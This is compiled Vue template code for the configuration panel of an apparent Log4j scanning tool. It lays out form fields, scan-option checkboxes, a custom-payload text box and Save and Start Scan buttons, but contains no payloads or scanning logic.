__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    ...{ class: "log4j-header-icon" },
    width: "15",
    height: "15",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
/** @type {__VLS_StyleScopedClasses['log4j-header-icon']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.path)({
    d: "M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.h3, __VLS_intrinsics.h3)({
    ...{ class: "log4j-card-title" },
});
/** @type {__VLS_StyleScopedClasses['log4j-card-title']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-card-body" },
});
/** @type {__VLS_StyleScopedClasses['log4j-card-body']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-form-row" },
});
/** @type {__VLS_StyleScopedClasses['log4j-form-row']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-form-group-horizontal" },
});
/** @type {__VLS_StyleScopedClasses['log4j-form-group-horizontal']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.label, __VLS_intrinsics.label)({
    ...{ class: "log4j-form-label" },
});
/** @type {__VLS_StyleScopedClasses['log4j-form-label']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.input)({
    type: "text",
    ...{ class: "log4j-form-input" },
    placeholder: "输入平台名称",
    value: (__VLS_ctx.moduleConfig.platform),
});
/** @type {__VLS_StyleScopedClasses['log4j-form-input']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-form-group-horizontal" },
});
/** @type {__VLS_StyleScopedClasses['log4j-form-group-horizontal']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.label, __VLS_intrinsics.label)({
    ...{ class: "log4j-form-label" },
});
/** @type {__VLS_StyleScopedClasses['log4j-form-label']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.input)({
    type: "text",
    ...{ class: "log4j-form-input" },
    placeholder: "http://example.com",
    value: (__VLS_ctx.moduleConfig.platformUrl),
});
/** @type {__VLS_StyleScopedClasses['log4j-form-input']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-checkbox-group" },
});
/** @type {__VLS_StyleScopedClasses['log4j-checkbox-group']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.input)({
    type: "checkbox",
    id: "log4j-mergeParams",
});
(__VLS_ctx.moduleConfig.mergeParams);
__VLS_asFunctionalElement1(__VLS_intrinsics.label, __VLS_intrinsics.label)({
    ...{ class: "log4j-checkbox-label" },
    for: "log4j-mergeParams",
});
/** @type {__VLS_StyleScopedClasses['log4j-checkbox-label']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-config-card" },
});
/** @type {__VLS_StyleScopedClasses['log4j-config-card']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-card-header" },
});
/** @type {__VLS_StyleScopedClasses['log4j-card-header']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    ...{ class: "log4j-header-icon" },
    width: "15",
    height: "15",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
/** @type {__VLS_StyleScopedClasses['log4j-header-icon']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.polygon)({
    points: "13 2 3 14 12 14 11 22 21 10 12 10 13 2",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.h3, __VLS_intrinsics.h3)({
    ...{ class: "log4j-card-title" },
});
/** @type {__VLS_StyleScopedClasses['log4j-card-title']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-card-body" },
});
/** @type {__VLS_StyleScopedClasses['log4j-card-body']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-options-grid" },
});
/** @type {__VLS_StyleScopedClasses['log4j-options-grid']} */ ;
for (const [option, index] of __VLS_vFor((__VLS_ctx.scanOptions))) {
    __VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
        key: (index),
        ...{ class: "log4j-option-item" },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-option-item']} */ ;
    __VLS_asFunctionalElement1(__VLS_intrinsics.input)({
        type: "checkbox",
        id: (`log4j-option${index}`),
    });
    (__VLS_ctx.moduleConfig.options[index]);
    __VLS_asFunctionalElement1(__VLS_intrinsics.label, __VLS_intrinsics.label)({
        ...{ class: "log4j-option-label" },
        for: (`log4j-option${index}`),
    });
    /** @type {__VLS_StyleScopedClasses['log4j-option-label']} */ ;
    (option);
    // @ts-ignore
    [activeMainTab, moduleConfig, moduleConfig, moduleConfig, moduleConfig, scanOptions,];
}
if (__VLS_ctx.moduleConfig.options[12]) {
    __VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
        ...{ class: "log4j-custom-payload-section" },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-custom-payload-section']} */ ;
    __VLS_asFunctionalElement1(__VLS_intrinsics.label, __VLS_intrinsics.label)({
        ...{ class: "log4j-form-label" },
    });
    /** @type {__VLS_StyleScopedClasses['log4j-form-label']} */ ;
    __VLS_asFunctionalElement1(__VLS_intrinsics.textarea, __VLS_intrinsics.textarea)({
        value: (__VLS_ctx.moduleConfig.customPayload),
        ...{ class: "log4j-form-textarea log4j-payload-editor" },
        placeholder: "输入自定义Log4j payload...",
        rows: "8",
    });
    /** @type {__VLS_StyleScopedClasses['log4j-form-textarea']} */ ;
    /** @type {__VLS_StyleScopedClasses['log4j-payload-editor']} */ ;
}
__VLS_asFunctionalElement1(__VLS_intrinsics.div, __VLS_intrinsics.div)({
    ...{ class: "log4j-action-section" },
});
/** @type {__VLS_StyleScopedClasses['log4j-action-section']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.button, __VLS_intrinsics.button)({
    ...{ onClick: (__VLS_ctx.saveConfig) },
    ...{ class: "log4j-btn log4j-btn-success" },
});
/** @type {__VLS_StyleScopedClasses['log4j-btn']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn-success']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    width: "14",
    height: "14",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.path)({
    d: "M19 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h11l5 5v11a2 2 0 0 1-2 2z",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.polyline)({
    points: "17 21 17 13 7 13 7 21",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.polyline)({
    points: "7 3 7 8 15 8",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.button, __VLS_intrinsics.button)({
    ...{ onClick: (__VLS_ctx.startScan) },
    ...{ class: "log4j-btn log4j-btn-primary" },
});
/** @type {__VLS_StyleScopedClasses['log4j-btn']} */ ;
/** @type {__VLS_StyleScopedClasses['log4j-btn-primary']} */ ;
__VLS_asFunctionalElement1(__VLS_intrinsics.svg, __VLS_intrinsics.svg)({
    width: "14",
    height: "14",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    'stroke-width': "2",
});
__VLS_asFunctionalElement1(__VLS_intrinsics.polygon)({
    points: "5 3 19 12 5 21 5 3",
});
// @ts-ignore
[moduleConfig, moduleConfig, saveConfig, startScan,];
const __VLS_export = (await Promise.resolve().then(() => __importStar(require('vue')))).defineComponent({});
exports.default = {};
//# sourceMappingURL=log4jScan.vue.js.map